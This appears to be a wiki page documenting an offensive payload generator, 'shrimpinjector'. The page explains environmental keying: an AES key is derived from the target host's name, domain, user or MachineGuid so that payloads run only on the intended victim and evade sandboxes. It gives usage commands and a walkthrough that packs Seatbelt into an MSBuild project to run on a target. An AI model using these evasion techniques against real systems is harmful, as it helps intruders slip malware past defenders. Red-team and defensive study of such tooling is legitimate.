# Environmental Keying

Environmental keying derives the AES encryption key from properties of the target host. The payload will only decrypt successfully on a machine that matches the specified values, preventing analysis on sandboxes or unintended workstations.

## Usage

```bash
# Key to a specific hostname
shrimpinjector powershell payload.exe --keying hostname=DC01

# Key to multiple properties (all must match)
shrimpinjector msbuild payload.exe --keying hostname=WS01,domain=CORP,user=jsmith

# Key to MachineGUID
shrimpinjector vbscript payload.exe --keying machineguid=12345678-1234-1234-1234-123456789abc
```

## Supported Properties

| Property | Source on target | Description |
|----------|-----------------|-------------|
| `hostname` | `Environment.MachineName` / `WScript.Network.ComputerName` | NetBIOS computer name |
| `domain` | `Environment.UserDomainName` / `WScript.Network.UserDomain` | Domain or workgroup name |
| `user` | `Environment.UserName` / `WScript.Network.UserName` | Current username |
| `machineguid` | `HKLM\SOFTWARE\Microsoft\Cryptography\MachineGuid` | Unique machine identifier |

Multiple properties can be combined with commas. **All specified properties must match** for decryption to succeed.

## How It Works

### Key derivation (attacker side)

1. A random **16-byte salt** is generated
2. Keying property names are **sorted alphabetically**
3. Values are **uppercased** and formatted as `name=VALUE\n`
4. The key is computed: `SHA-256(salt + keying_string)` → 32-byte AES key
5. A standard 16-byte AES IV is generated

### What's embedded in the payload

- The **salt** (base64) — needed to reconstruct the hash
- The **property names** (e.g., `hostname,domain`) — tells the payload which values to read
- The **IV** (base64) — for AES-CBC decryption
- The encrypted payload data

### What is NOT embedded

- The **property values** — these are never stored in the payload
- The **derived key** — computed at runtime from the target's own properties

This means static analysis of the payload reveals which properties are checked but **not what values are expected**.

### Decryption on target

1. The payload reads its own environment for the specified properties
2. Values are uppercased and combined with the embedded salt
3. `SHA-256(salt + keying_string)` reconstructs the AES key
4. If the key matches (correct target), decryption succeeds
5. If the key doesn't match (wrong machine), `CryptographicException` is caught and the payload exits silently with a "key mismatch" message to stderr

### Implementation by payload family

| Family | How properties are read |
|--------|------------------------|
| C# LOLBins | `Environment.MachineName`, `Environment.UserDomainName`, `Environment.UserName`, Registry for MachineGuid |
| PowerShell | `$env:COMPUTERNAME`, `$env:USERDOMAIN`, `$env:USERNAME`, `Get-ItemProperty` for MachineGuid |
| VBS/HTA/VBA/WSF | `WScript.Network.ComputerName`, `.UserDomain`, `.UserName`, `WMI StdRegProv` for MachineGuid |

## Constraints

- **Requires AES encryption** — cannot combine with `-e xor`
- **Mutually exclusive with `--key`** — keying derives the key; supplying one manually contradicts the mechanism
- **Not supported by:** native DLL types (`control`, `msiexec`, `odbcconf`, `mavinject`, `te`), `csi`, `shellcode`, `certutil`
- **Supported by:** all C# LOLBins (except `csi`), all script-based types, all scriptlet/XSL/INF types, `wsf`, `pcalua`

## Example Walkthrough

```bash
$ shrimpinjector msbuild Seatbelt.exe --keying hostname=WS01,domain=CORP -o seatbelt.csproj
```

Output:
```
[*] Assembly: Seatbelt.exe (438272 bytes)
[*] Mode: AES-256-CBC + environmental keying
[*] Keying: domain,hostname
[*]   domain = CORP
[*]   hostname = WS01
[*] Salt:    a1b2c3d4e5f6...
[*] Derived: 9f8e7d6c5b4a...
[*] AES IV:  1234567890ab...
[*] Encrypted payload: 584376 chars base64
[+] Written: seatbelt.csproj (571 KB)
[*] On target:
    C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe seatbelt.csproj
```

When run on a machine with hostname `WS01` and domain `CORP`, the payload decrypts and executes. On any other machine, it fails with "Decryption failed -- key mismatch (wrong target?)".

---

**See also:** [[Encryption]], [[Payload-Types]]
